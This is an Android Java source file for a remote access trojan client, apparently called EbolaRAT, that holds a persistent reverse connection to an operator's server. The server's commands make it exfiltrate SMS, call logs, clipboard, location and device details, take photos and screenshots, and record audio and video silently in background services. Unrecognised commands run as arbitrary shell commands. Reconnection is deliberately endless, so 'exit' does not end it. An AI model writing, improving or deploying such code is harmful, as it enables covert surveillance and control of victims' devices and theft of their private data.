package com.example.reverseshell2;

import android.app.Activity;
import android.content.Context;
import android.content.Intent;
import android.net.ConnectivityManager;
import android.net.Network;
import android.net.NetworkCapabilities;
import android.net.NetworkRequest;
import android.os.Build;
import android.util.Log;


import com.example.reverseshell2.Payloads.*;
import com.example.reverseshell2.Payloads.audioManager;
import com.example.reverseshell2.Payloads.videoRecorder;

import java.io.BufferedReader;
import java.io.InputStream;
import java.io.InputStreamReader;
import java.io.OutputStream;
import java.io.PrintWriter;
import java.net.InetSocketAddress;
import java.net.Socket;
import java.net.SocketException;
import java.net.SocketTimeoutException;
import java.nio.charset.StandardCharsets;
import java.util.concurrent.ExecutorService;
import java.util.concurrent.Executors;

/**
 * TcpClient : connexion client vers le serveur EbolaRAT en mode multi-client.
 *
 * Caracteristiques :
 *  - Un deviceId unique genere au premier lancement (DeviceIdManager) et persisté.
 *  - Handshake des la connexion : envoi d'une frame JSON {"action":"hello",...}.
 *  - Protocole de frame : [4 octets len][header JSON][payload] (voir JsonFrame).
 *  - Lecture des commandes en arrière-plan (thread dedie).
 *  - Reconnexion automatique en cas de coupure.
 *  - Chaque commande reçue est traitee et une reponse frame est renvoyee.
 *  - Compatible avec le mode headless : tourne via mainService, survivant a
 *    onPause/onDestroy de l'UI.
 *
 * Cette classe remplace tcpConnection pour le nouveau protocole multi-client.
 * tcpConnection est conserve pour la compatibilite legacy (mono-client, texte brut).
 */
public class TcpClient extends Thread {
    private static final String TAG = "TcpClientClass";
    private static final int CONNECT_TIMEOUT = 5000;
    // [FIX] reconnexion : backoff exponentiel 3s -> 30s + jitter 0-2s
    private static final int RECONNECT_BASE_DELAY_MS = 3000;
    private static final int RECONNECT_MAX_DELAY_MS = 30000;
    private static final long RECONNECT_JITTER_MS = 2000;
    private static final int MAX_RECONNECT_ATTEMPTS_FOR_BACKOFF = 5;
    // [FIX] timeout de lecture : le serveur envoie un ping toutes les 30s,
    // si rien n'arrive pendant 90s la liaison est consideree morte.
    private static final int READ_TIMEOUT_MS = 90000;
    // [FIX] commandes shell : executees hors du thread lecteur (le thread lecteur
    // doit toujours pouvoir lire les pings et les commandes suivantes) avec un
    // timeout pour ne jamais bloquer indefiniment sur une commande interactive.
    private static final long SHELL_TIMEOUT_MS = 30000;
    private static final ExecutorService SHELL_EXECUTOR =
            Executors.newSingleThreadExecutor(r -> {
                Thread t = new Thread(r, "shell-worker");
                t.setDaemon(true);
                return t;
            });
    // [FIX] toutes les ecritures socket passent par ce worker unique :
    //  - jamais d'ecriture reseau sur le thread UI (sinon NetworkOnMainThreadException,
    //    ex. callback photo Camera callback sur le main looper) ;
    //  - frames serialisees, pas d'entrelacement entre plusieurs workers.
    private static final ExecutorService SEND_EXECUTOR =
            Executors.newSingleThreadExecutor(r -> {
                Thread t = new Thread(r, "send-worker");
                t.setDaemon(true);
                return t;
            });
    // [FIX] commandes potentiellement lentes (GPS, SMS, call logs, vibrate...) :
    // executees hors du thread lecteur pour ne pas geler le heartbeat.
    private static final ExecutorService COMMAND_EXECUTOR =
            Executors.newCachedThreadPool(r -> {
                Thread t = new Thread(r, "cmd-worker");
                t.setDaemon(true);
                return t;
            });
    // Reference vers le client courant pour les services (audio/video) du meme process.
    private static volatile TcpClient CURRENT = null;

    private final Context context;
    private final Activity activity;

    private volatile Socket socket;
    private volatile OutputStream out;
    private volatile boolean running = false;
    private volatile boolean shellMode = false;
    // [FIX] passe a true des que le serveur acquitte le hello (hello-ack)
    private volatile boolean handshakeDone = false;
    // [FIX] reveil de la boucle de reconnexion quand le reseau revient
    private volatile boolean wakeReconnect = false;
    private ConnectivityManager.NetworkCallback networkCallback = null;
    // [FIX] reseau qui portait la socket au moment de la connexion : permet de
    // ne fermer la socket que si CE reseau disparait (pas sur un evenement
    // concernant un autre reseau, ex. cellulaire pendant une session Wi-Fi).
    private volatile Network connectNetwork = null;

    // Dependances metier (instanciees une fois)
    private final functions functions;
    private final ipAddr ipAddr = new ipAddr();
    private final vibrate vibrate;
    private final readSMS readSMS;
    private final locationManager locationManager;
    private final audioManager audioManager;
    private final com.example.reverseshell2.Payloads.videoRecorder videoRecorder;
    private final com.example.reverseshell2.Payloads.readCallLogs readCallLogs;
    private final com.example.reverseshell2.Payloads.newShell newShell;
    private final CameraPreview cameraPreview;

    private String deviceId;
    // [FIX] sessionId attribue par le serveur (hello-ack), renvoye dans chaque frame
    private volatile String sessionId = "";

    public TcpClient(Activity activity, Context context) {
        this.activity = activity;
        this.context = context.getApplicationContext();
        this.functions = new functions(activity);
        this.vibrate = new vibrate(context);
        this.readSMS = new readSMS(context);
        this.locationManager = new locationManager(context, activity);
        this.audioManager = new audioManager();
        this.videoRecorder = new videoRecorder();
        this.readCallLogs = new readCallLogs(context, activity);
        this.newShell = new newShell(activity, context);
        this.cameraPreview = new CameraPreview(context);
        this.deviceId = DeviceIdManager.getDeviceId(context);
        CURRENT = this;
    }

    /** [FIX] permet aux services (audio/video) d'envoyer des frames au serveur. */
    public static void sendFromService(String action, String text) {
        TcpClient c = CURRENT;
        if (c != null) {
            c.sendResponse(action, text);
        }
    }

    @Override
    public void run() {
        running = true;
        int attempt = 0;
        registerNetworkWatcher();
        try {
            while (running) {
                try {
                    connectAndLoop();
                } catch (Throwable e) {
                    // [FIX] Throwable (pas seulement Exception) : le thread de reconnexion
                    // ne doit jamais mourir silencieusement et laisser le service croire
                    // que le client tourne encore.
                    Log.e(TAG, "Connexion perdue vers " + config.IP + ":" + config.port + ": " + e);
                }
                // [FIX] si le handshake avait ete confirme pendant cette connexion,
                // on reinitialise le backoff (la prochaine reconnexion repart a 3s).
                if (handshakeDone) {
                    attempt = 0;
                }
                if (running) {
                    attempt++;
                    sleepBeforeReconnect(attempt);
                }
            }
        } finally {
            running = false;
            unregisterNetworkWatcher();
            closeQuietly();
        }
    }

    /** [FIX] Surveille le retour du reseau pour ne pas attendre le backoff complet. */
    private void registerNetworkWatcher() {
        try {
            final ConnectivityManager cm = (ConnectivityManager)
                    context.getSystemService(Context.CONNECTIVITY_SERVICE);
            if (cm == null) {
                return;
            }
            networkCallback = new ConnectivityManager.NetworkCallback() {
                @Override
                public void onAvailable(Network network) {
                    // [FIX] ne jamais couper une session etablie lors d'un
                    // changement de reseau par defaut : on ecourte seulement
                    // l'attente de backoff si le client est deconnecte.
                    if (!isConnected()) {
                        Log.d(TAG, "Reseau disponible -> reconnexion immediate");
                        wakeReconnect = true;
                    }
                }

                @Override
                public void onLost(Network network) {
                    // [FIX] ne fermer la socket que si le reseau qui la portait
                    // a disparu. Les pertes d'un autre reseau (cellulaire alors
                    // que la session passe par le Wi-Fi, second reseau, VPN...)
                    // provoquaient des deconnexions intempestives en boucle.
                    Network bound = connectNetwork;
                    boolean socketNetworkLost;
                    if (bound != null) {
                        socketNetworkLost = bound.equals(network);
                    } else {
                        socketNetworkLost = Build.VERSION.SDK_INT >= Build.VERSION_CODES.M
                                && cm.getActiveNetwork() == null;
                    }
                    if (socketNetworkLost && isConnected()) {
                        Log.d(TAG, "Reseau de la socket perdu -> reconnexion");
                        wakeReconnect = true;
                        closeQuietly();
                    } else {
                        Log.d(TAG, "Reseau tiers perdu : session conservee");
                    }
                }
            };
            // [FIX] API 24+ : ne suivre que le reseau par defaut de l'app
            // (registerNetworkCallback suivait tous les reseaux Internet et
            // declenchait onLost pour des reseaux que la socket n'utilisait pas).
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.N) {
                cm.registerDefaultNetworkCallback(networkCallback);
            } else {
                NetworkRequest request = new NetworkRequest.Builder()
                        .addCapability(NetworkCapabilities.NET_CAPABILITY_INTERNET)
                        .build();
                cm.registerNetworkCallback(request, networkCallback);
            }
        } catch (Throwable t) {
            Log.w(TAG, "Surveillance reseau indisponible: " + t);
            networkCallback = null;
        }
    }

    private void unregisterNetworkWatcher() {
        if (networkCallback == null) {
            return;
        }
        try {
            ConnectivityManager cm = (ConnectivityManager)
                    context.getSystemService(Context.CONNECTIVITY_SERVICE);
            if (cm != null) {
                cm.unregisterNetworkCallback(networkCallback);
            }
        } catch (Throwable ignored) {
        }
        networkCallback = null;
    }

    /** [FIX] Attente avant reconnexion : backoff exponentiel + jitter aleatoire. */
    private void sleepBeforeReconnect(int attempt) {
        int exp = Math.min(Math.max(attempt - 1, 0), MAX_RECONNECT_ATTEMPTS_FOR_BACKOFF);
        long base = (long) Math.min((double) RECONNECT_MAX_DELAY_MS,
                RECONNECT_BASE_DELAY_MS * Math.pow(2, exp));
        long jitter = (long) (Math.random() * RECONNECT_JITTER_MS);
        long total = base + jitter;
        Log.d(TAG, "Reconnexion dans " + total + " ms (tentative " + attempt + ")");
        long deadline = System.currentTimeMillis() + total;
        // [FIX] attente decoupee : un retour reseau (wakeReconnect) ecourte le backoff.
        while (running && !wakeReconnect) {
            long remaining = deadline - System.currentTimeMillis();
            if (remaining <= 0) {
                break;
            }
            try {
                Thread.sleep(Math.min(200L, remaining));
            } catch (InterruptedException ignored) {
            }
        }
        wakeReconnect = false;
    }

    public void stopClient() {
        running = false;
        shellMode = false;
        wakeReconnect = true;
        closeQuietly();
    }

    /* ------------------------------------------------------------------ */
    /* Connexion + boucle de lecture                                      */
    /* ------------------------------------------------------------------ */
    private void connectAndLoop() throws Exception {
        // [FIX] nouvelle connexion -> nouvelle session : on repart d'un sessionId vide
        // et d'un handshake non confirme.
        sessionId = "";
        handshakeDone = false;

        try {
            Socket s = new Socket();
            // affectee tot pour que closeQuietly() ferme aussi en cas d'echec de connect
            socket = s;
            // [FIX] memorise le reseau par defaut qui porte la socket (API 23+)
            // pour ne pas la fermer sur onLost d'un reseau tiers.
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) {
                try {
                    ConnectivityManager cm = (ConnectivityManager)
                            context.getSystemService(Context.CONNECTIVITY_SERVICE);
                    if (cm != null) {
                        connectNetwork = cm.getActiveNetwork();
                    }
                } catch (Throwable t) {
                    Log.w(TAG, "Reseau actif indetermine: " + t);
                }
            }
            s.connect(new InetSocketAddress(config.IP, Integer.parseInt(config.port)), CONNECT_TIMEOUT);
            // [FIX] timeout de lecture : si le serveur ne repond plus (ou plus de ping recu)
            // pendant READ_TIMEOUT_MS, la lecture echoue -> reconnexion automatique.
            s.setSoTimeout(READ_TIMEOUT_MS);
            try {
                s.setKeepAlive(true);
            } catch (Exception ignored) {
            }
            try {
                s.setTcpNoDelay(true);
            } catch (Exception ignored) {
            }
            out = s.getOutputStream();

            // Handshake : identification du client vers le serveur
            sendHello();

            Log.d(TAG, "Connecte au serveur " + config.IP + ":" + config.port +
                    " (deviceId=" + deviceId + ")");

            InputStream in = s.getInputStream();
            while (running && socket == s && !s.isClosed()) {
                try {
                    JsonFrame.Frame frame = JsonFrame.readFrame(in);
                    if (frame == null) {
                        Log.d(TAG, "Serveur a ferme la connexion");
                        break;
                    }
                    handleFrame(frame);
                } catch (SocketTimeoutException e) {
                    // [FIX] aucun octet recu pendant READ_TIMEOUT_MS (heartbeat perdu)
                    // -> liaison consideree morte, on sort pour reconnecter.
                    Log.w(TAG, "Timeout de lecture (" + READ_TIMEOUT_MS + " ms) : liaison consideree morte");
                    break;
                } catch (SocketException e) {
                    Log.d(TAG, "Socket exception: " + e.getMessage());
                    break;
                } catch (Exception e) {
                    Log.e(TAG, "Erreur lecture frame", e);
                    break;
                }
            }
        } finally {
            closeQuietly();
        }
    }

    private void sendHello() throws Exception {
        JSONObjectLike info = new JSONObjectLike();
        info.put("model", android.os.Build.MODEL);
        info.put("sdk", String.valueOf(android.os.Build.VERSION.SDK_INT));
        info.put("manufacturer", android.os.Build.MANUFACTURER);
        info.put("brand", android.os.Build.BRAND);

        // On envoie le handshake sous forme de frame JSON. Comme JsonFrame.send
        // attend un JSONObject Android, on construit une chaine JSON manuellement
        // pour eviter d'ajouter une dependance org.json cote client si absente.
        String infoJson = info.toString();
        String totalStr = "{\"clientId\":\"" + deviceId + "\"," +
                "\"action\":\"hello\"," +
                "\"info\":" + infoJson;
        // [FIX] token optionnel (config.TOKEN) pour l'auth serveur EBOLARAT_TOKEN
        if (config.TOKEN != null && !config.TOKEN.isEmpty()) {
            totalStr += ",\"token\":\"" + config.TOKEN + "\"";
        }
        String helloPayload = totalStr + "}";
        if (!JsonFrame.sendText(out, deviceId, "", "hello", "command", helloPayload)) {
            throw new java.io.IOException("envoi hello impossible");
        }
    }

    /* ------------------------------------------------------------------ */
    /* Dispatch des commandes recues                                      */
    /* ------------------------------------------------------------------ */
    private void handleFrame(JsonFrame.Frame frame) throws Exception {
        String action = frame.action == null ? "" : frame.action.trim();
        String payload = new String(frame.payload, StandardCharsets.UTF_8).trim();
        Log.d(TAG, "Recu action=" + action + " payload=" + (payload.length() > 200 ? payload.substring(0, 200) : payload));

        // [FIX] le serveur renvoie son sessionId dans hello-ack : on le stocke et on envoie
        // ensuite ce sessionId dans toutes nos frames.
        if (action.equalsIgnoreCase("hello-ack")) {
            if (frame.sessionId != null && !frame.sessionId.isEmpty()) {
                sessionId = frame.sessionId;
            } else if (frame.extra != null) {
                sessionId = frame.extra.optString("sessionId", sessionId);
            }
            // [FIX] handshake confirme : reinitialise le backoff de reconnexion
            handshakeDone = true;
            wakeReconnect = false;
            Log.d(TAG, "hello-ack recu, sessionId=" + sessionId);
            return;
        }

        // [FIX] handshake refuse par le serveur (token invalide, clientId deja connecte...) :
        // fermer la socket pour forcer la boucle de reconnexion sans executer de shell.
        if (action.equalsIgnoreCase("hello-nack")) {
            Log.w(TAG, "hello-nack recu (" + payload + ") -> reconnexion");
            closeQuietly();
            return;
        }

        // [FIX] heartbeat : le serveur envoie "ping", le client repond "pong".
        // Traite avant le mode shell pour ne jamais l'executer comme commande.
        if (action.equalsIgnoreCase("ping")) {
            sendResponse("pong", "");
            return;
        }

        // [FIX] le serveur envoie action="cmd" + commande complete dans le payload
        // (ex: payload="getSMS inbox"). On derive l'action du premier mot.
        boolean fromCmdFrame = false;
        String cmdArgs = payload;
        if (action.equalsIgnoreCase("cmd") && !payload.isEmpty()) {
            String[] parts = payload.split("\\s+", 2);
            action = parts[0];
            cmdArgs = parts.length > 1 ? parts[1].trim() : "";
            fromCmdFrame = true;
        }

        // Mode shell interactif : toute commande est executee localement
        if (shellMode) {
            String shellLine = payload;
            if (action.equalsIgnoreCase("exit") || shellLine.trim().equalsIgnoreCase("exit")) {
                shellMode = false;
                sendResponse("shell", "----------Exiting Shell----------");
                return;
            }
            executeShellCommand(shellLine);
            return;
        }

        try {
        switch (action.toLowerCase()) {
            case "hello":
                // Deja authentifie, on ignore ou on renvoie un ack
                sendResponse("hello-ack", "{\"status\":\"ok\",\"clientId\":\"" + deviceId + "\"}");
                break;

            case "deviceinfo":
                sendResponse("deviceinfo", functions.deviceInfo());
                break;

            case "getip":
                String ip = ipAddr.getIPAddress(true);
                sendResponse("getip", ip.isEmpty() ? "Adresse IP indisponible\n" : "Device Ip: " + ip + "\n");
                break;

            case "getmacaddress":
                String mac = ipAddr.getMACAddress(null);
                sendResponse("getmacaddress", mac.isEmpty() ? "Adresse MAC indisponible\n" : mac + "\n");
                break;

            case "getsimdetails":
                runAsyncCommand("getsimdetails", new Runnable() {
                    @Override
                    public void run() {
                        sendResponse("getsimdetails", functions.getPhoneNumber(context) + "\n");
                    }
                });
                break;

            case "getclipdata":
                final String clip = functions.readFromClipboard(context);
                if (clip != null) {
                    sendResponse("getclipdata", clip + "\n");
                } else {
                    sendResponse("getclipdata", "No Clipboard Data Present\n");
                }
                break;

            case "getlocation":
                sendResponse("getlocation", "getLocation\n");
                runAsyncCommand("getlocation", new Runnable() {
                    @Override
                    public void run() {
                        String loc = locationManager.getLocation();
                        sendResponse("getlocation-result", loc + "\nEND123\n");
                    }
                });
                break;

            case "camlist":
                sendResponse("camlist", functions.get_numberOfCameras());
                break;

            case "vibrate":
                try {
                    final int times = Integer.parseInt(cmdArgs.trim());
                    if (times < 1 || times > 10) {
                        sendResponse("vibrate", "Usage: vibrate <nombre entre 1 et 10>\n");
                        break;
                    }
                    runAsyncCommand("vibrate", new Runnable() {
                        @Override
                        public void run() {
                            vibrate.vib(times);
                            sendResponse("vibrate", "Vibrating " + times + " time successful.\n");
                        }
                    });
                } catch (NumberFormatException e) {
                    sendResponse("vibrate", "Usage: vibrate <number>\n");
                }
                break;

            case "getsms":
                final String boxName = cmdArgs.trim().toLowerCase();
                if (!boxName.equals("inbox") && !boxName.equals("sent")) {
                    sendResponse("getsms", "Usage: getSMS inbox|sent\n");
                    break;
                }
                sendResponse("getsms", "readSMS " + boxName + "\n");
                runAsyncCommand("getsms", new Runnable() {
                    @Override
                    public void run() {
                        sendResponse("getsms-data", readSMS.readSMSBox(boxName) + "\nEND123\n");
                    }
                });
                break;

            case "getcalllogs":
                sendResponse("getcalllogs", "callLogs\n");
                runAsyncCommand("getcalllogs", new Runnable() {
                    @Override
                    public void run() {
                        String logs = readCallLogs.readLogs();
                        if (logs == null || logs.trim().isEmpty()) {
                            sendResponse("getcalllogs-data", "No call logs found on the device\nEND123\n");
                        } else {
                            sendResponse("getcalllogs-data", logs + "\nEND123\n");
                        }
                    }
                });
                break;

            case "startaudio":
                // [FIX] service de fond sans notification dediee : mainService est deja
                // un service de premier plan qui maintient le processus vivant.
                startBackgroundService(new Intent(context, audioManager.class)
                        .putExtra("ins", "startFore"), "startaudio");
                sendResponse("startaudio", "Audio recording started.\n");
                break;

            case "stopaudio":
            case "stopaudio123":
                startBackgroundService(new Intent(context, audioManager.class)
                        .putExtra("ins", "stopFore"), "stopaudio");
                sendResponse("stopaudio", "Audio recording stopped.\n");
                break;

            case "startvideo":
                try {
                    final int camId = Integer.parseInt(cmdArgs.trim());
                    startBackgroundService(new Intent(context, videoRecorder.class)
                            .putExtra("ins", "startFore")
                            .putExtra("cameraid", String.valueOf(camId)), "startvideo");
                    sendResponse("startvideo", "Video recording started.\n");
                } catch (NumberFormatException e) {
                    sendResponse("startvideo", "Usage: startVideo <cameraId>\n");
                }
                break;

            case "stopvideo":
                startBackgroundService(new Intent(context, videoRecorder.class)
                        .putExtra("ins", "stopFore"), "stopvideo");
                sendResponse("stopvideo", "Video recording stopped.\n");
                break;

            case "shell":
                shellMode = true;
                sendResponse("shell", "----------Starting Shell----------\n");
                break;

            case "takepic":
                try {
                    final int id = Integer.parseInt(cmdArgs.trim());
                    if (activity != null) {
                        functions.getScreenUp(activity);
                    }
                    // [FIX] l'image est renvoyee via une frame payload (pas d'ecriture brute
                    // qui desynchroniserait le framing du serveur)
                    sendResponse("takepic", "IMAGE\n");
                    cameraPreview.startUpWithCallback(id, new CameraPreview.PhotoCallback() {
                        @Override
                        public void onPhoto(String base64) {
                            if (base64 == null || base64.isEmpty()) {
                                sendResponse("takepic", "Echec de la photo (camera indisponible ou occupee).\n");
                            } else {
                                sendResponse("takepic-image", base64);
                            }
                        }
                    });
                } catch (NumberFormatException e) {
                    sendResponse("takepic", "Usage: takepic <cameraId> (voir camList)\n");
                }
                break;

            case "screenshot":
            case "screencap":
                // Capture d'ecran : root silencieux (screencap), sinon repli
                // MediaProjection avec consentement systeme sur l'appareil.
                sendResponse("screenshot", "Capture d'ecran en cours...\n");
                ScreenCapture.capture(context, new ScreenCapture.Callback() {
                    @Override
                    public void onResult(String base64, String error) {
                        if (base64 != null && !base64.isEmpty()) {
                            sendResponse("screenshot-image", base64);
                        } else {
                            sendResponse("screenshot", "Echec capture d'ecran: " +
                                    (error == null ? "inconnu" : error) + "\n");
                        }
                    }
                });
                break;

            case "clear":
                sendResponse("clear", "Hello there, welcome to reverse shell \n");
                break;

            case "exit":
            case "bye":
                sendResponse("bye", "Goodbye\n");
                try {
                    Thread.sleep(150);
                } catch (InterruptedException ignored) {
                }
                // [FIX] seule la desinstallation doit couper definitivement la
                // connexion : on ferme uniquement la session courante, la boucle
                // de reconnexion infinie se reconnecte automatiquement.
                wakeReconnect = true;
                closeQuietly();
                break;

            default:
                // Commande inconnue : on tente quand même en mode shell one-shot si le serveur l'envoie
                if (!action.isEmpty()) {
                    // [FIX] le payload d'une frame 'cmd' contient DEJA la commande complete
                    // (ex: "echo hello") : ne pas la prefixer avec le premier mot.
                    String shellCmd = (fromCmdFrame && !payload.isEmpty())
                            ? payload
                            : action + (payload.isEmpty() ? "" : " " + payload);
                    executeShellCommand(shellCmd);
                } else {
                    sendResponse("error", "Unknown Command\n");
                }
                break;
        }
        } catch (Throwable t) {
            // [FIX] une commande qui echoue ne doit JAMAIS couper la session :
            // on renvoie une erreur et le thread lecteur continue (ping/pong, commandes suivantes).
            Log.e(TAG, "Erreur commande '" + action + "'", t);
            sendResponse("error", "Erreur commande '" + action + "': " + t + "\n");
        }
    }

    /** Demarre un service de fond interne (audio/video) sans notification visible. */
    private void startBackgroundService(Intent intent, final String actionName) {
        try {
            context.startService(intent);
        } catch (Throwable t) {
            Log.e(TAG, "startService " + actionName + " impossible", t);
            sendResponse("error", "Erreur commande '" + actionName + "': " + t + "\n");
        }
    }

    /** Execute une tache hors du thread lecteur, avec capture d'erreur. */
    private void runAsyncCommand(final String action, final Runnable task) {
        COMMAND_EXECUTOR.submit(new Runnable() {
            @Override
            public void run() {
                try {
                    task.run();
                } catch (Throwable t) {
                    Log.e(TAG, "Erreur commande async '" + action + "'", t);
                    sendResponse("error", "Erreur commande '" + action + "': " + t + "\n");
                }
            }
        });
    }

    /* ------------------------------------------------------------------ */
    /* Shell one-shot                                                     */
    /* ------------------------------------------------------------------ */
    private void executeShellCommand(final String command) {
        // [FIX] execution asynchrone : une commande lente ou bloquante (ex: shell
        // interactif sans -c) ne doit JAMAIS geler le thread lecteur de frames
        // (sinon plus de pong -> session zombie, et plus aucune commande traitee).
        SHELL_EXECUTOR.submit(new Runnable() {
            @Override
            public void run() {
                String result = runShellCommand(command, SHELL_TIMEOUT_MS);
                sendResponse("shell-result", result);
            }
        });
    }

    private String runShellCommand(String command, long timeoutMs) {
        Process p = null;
        final StringBuffer result = new StringBuffer();
        try {
            // [FIX] '-c' : le shell execute la commande puis se termine.
            // Sans '-c', /system/bin/sh restait interactif et readLine() bloquait
            // indefiniment (stdin jamais ferme) -> thread lecteur fige.
            ProcessBuilder pb = new ProcessBuilder("/system/bin/sh", "-c", command);
            pb.redirectErrorStream(true);
            p = pb.start();
            try {
                p.getOutputStream().close();
            } catch (Exception ignored) {
            }
            final java.io.InputStream pi = p.getInputStream();
            Thread reader = new Thread(new Runnable() {
                @Override
                public void run() {
                    try (BufferedReader br = new BufferedReader(
                            new InputStreamReader(pi, StandardCharsets.UTF_8))) {
                        String line;
                        while ((line = br.readLine()) != null) {
                            result.append(line).append("\n");
                        }
                    } catch (Exception ignored) {
                    }
                }
            }, "shell-reader");
            reader.setDaemon(true);
            reader.start();

            long deadline = System.currentTimeMillis() + timeoutMs;
            boolean exited = false;
            while (System.currentTimeMillis() < deadline) {
                try {
                    p.exitValue();
                    exited = true;
                    break;
                } catch (IllegalThreadStateException stillRunning) {
                    try {
                        Thread.sleep(50);
                    } catch (InterruptedException ie) {
                        Thread.currentThread().interrupt();
                        break;
                    }
                }
            }
            if (!exited) {
                result.append("\n[commande interrompue apres ")
                        .append(timeoutMs / 1000).append("s]\n");
            }
            p.destroy();
            reader.join(500);
            return result.toString();
        } catch (Exception e) {
            Log.e(TAG, "Shell command error", e);
            return "Error: " + e.getMessage() + "\n";
        } finally {
            if (p != null) {
                try {
                    p.destroy();
                } catch (Exception ignored) {
                }
            }
        }
    }

    /* ------------------------------------------------------------------ */
    /* Envoi de reponses encadrees                                        */
    /* ------------------------------------------------------------------ */
    private void sendResponse(final String action, final String text) {
        // [FIX] capture flux + sessionId au moment de l'appel puis ecriture differee sur
        // SEND_EXECUTOR (jamais sur le main thread, jamais entrelacee entre reponses).
        final OutputStream stream = out;
        final String sid = sessionId;
        if (stream == null) {
            return;
        }
        SEND_EXECUTOR.submit(new Runnable() {
            @Override
            public void run() {
                try {
                    if (!JsonFrame.sendText(stream, deviceId, sid, action, "command", text)) {
                        Log.e(TAG, "sendResponse error: ecriture frame impossible");
                        // [FIX] une ecriture qui echoue signifie une socket morte :
                        // on la ferme pour relancer immediatement la reconnexion
                        // (au lieu d'attendre le timeout de lecture de 90 s).
                        if (stream == out) {
                            closeQuietly();
                        }
                    }
                } catch (Exception e) {
                    Log.e(TAG, "sendResponse error", e);
                    if (stream == out) {
                        closeQuietly();
                    }
                }
            }
        });
    }

    /** Envoi binaire brut (ex: image) sur le flux courant. */
    public static void writeRaw(byte[] data) {
        if (sOut == null) {
            return;
        }
        try {
            sOut.write(data);
            sOut.flush();
        } catch (Exception e) {
            Log.e(TAG, "writeRaw error", e);
        }
    }

    private synchronized void closeQuietly() {
        OutputStream o = out;
        Socket s = socket;
        out = null;
        socket = null;
        connectNetwork = null;
        try {
            if (o != null) o.close();
        } catch (Exception ignored) {
        }
        try {
            if (s != null) s.close();
        } catch (Exception ignored) {
        }
    }

    // --- Acces statique pour compatibilite avec les anciens Payloads (legacy out) ---
    private static OutputStream sOut = null;

    public static OutputStream getStaticOut() {
        return sOut;
    }

    public void setStaticOut(OutputStream os) {
        sOut = os;
    }

    public boolean isConnected() {
        return socket != null && !socket.isClosed() && out != null;
    }

    public boolean isRunning() {
        return running;
    }

    public String getDeviceId() {
        return deviceId;
    }

    /* Petit helper JSON sans dependance org.json (evite les conflits de build) */
    private static class JSONObjectLike {
        private final java.util.Map<String, String> map = new java.util.LinkedHashMap<>();
        public JSONObjectLike put(String k, String v) { map.put(k, v); return this; }
        @Override
        public String toString() {
            StringBuilder sb = new StringBuilder("{");
            boolean first = true;
            for (java.util.Map.Entry<String, String> e : map.entrySet()) {
                if (!first) sb.append(",");
                sb.append("\"").append(escapeJson(e.getKey())).append("\":\"").append(escapeJson(e.getValue())).append("\"");
                first = false;
            }
            sb.append("}");
            return sb.toString();
        }
        private String escapeJson(String s) {
            return s.replace("\\", "\\\\").replace("\"", "\\\"").replace("\n", "\\n").replace("\r", "\\r").replace("\t", "\\t");
        }
    }
}
